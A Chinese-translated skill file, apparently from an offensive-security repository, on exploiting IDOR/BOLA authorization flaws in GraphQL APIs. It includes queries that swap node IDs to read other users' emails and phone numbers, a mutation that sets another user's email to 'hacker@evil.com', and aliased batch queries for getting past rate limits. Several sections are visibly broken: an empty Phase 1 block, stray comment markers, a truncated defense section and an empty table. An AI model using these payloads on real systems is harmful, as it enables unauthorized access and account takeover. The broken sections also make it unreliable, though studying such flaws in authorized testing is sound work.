---
name: graphql-idor
title: GraphQL IDOR（BOLA）利用
description: 专门针对 GraphQL API 识别并利用不安全的直接对象引用（IDOR）或对象级授权缺失（BOLA）漏洞。本技能聚焦于操纵节点 ID、修改变量以及利用别名来访问未授权的数据。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [graphql, idor, bola, api-security, bug-hunting, authorization]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/apis/graphql-idor/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# GraphQL IDOR（BOLA）利用

## 使用场景
- 在审计以 GraphQL 作为 API 层的现代 Web 应用时。
- 用于测试图中各个对象（节点）的授权控制，确保用户无法访问或修改属于其他用户的节点。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 及常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：识别 Schema 与 ID

```text
# 概念：```

### 阶段 2：拦截并修改查询

```graphql
# query getUser {
  user(id: "VXNlcjoxNTA=") {
    id
    email
    personalPhone
  }
}
```

```graphql
# query getUser {
  user(id: "VXNlcjoxNTE=") {
    id
    email
    personalPhone
  }
}
```

### 阶段 3：利用变更操作（状态改变）

```graphql
# mutation {
  updateUserProfile(input: {
    userId: "VXNlcjoxNTE=",
    email: "hacker@evil.com"
  }) {
    success
  }
}
```

### 阶段 4：批量查询与别名（绕过速率限制 / 自动化）

```graphql
# query {
  user1: user(id: "1") { email }
  user2: user(id: "2") { email }
  user3: user(id: "3") { email }
}
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Identify Node ] --> B{Node ID modified ]}
    B -->|Yes| C[Check Response ]
    B -->|No| D[Check Context ]
    C --> E[Verify Data ]
```


## 🔵 蓝队检测与防御
- **对象级授权**：**上下文感知的解析器**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
GraphQL IDOR — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- OWASP：[API1:2019 Broken Object Level Authorization](https://owasp.org/API-Security/editions/2019/en/0x11-t1/)
- PortSwigger：[GraphQL API Vulnerabilities](https://portswigger.net/web-security/graphql)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/apis/graphql-idor/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
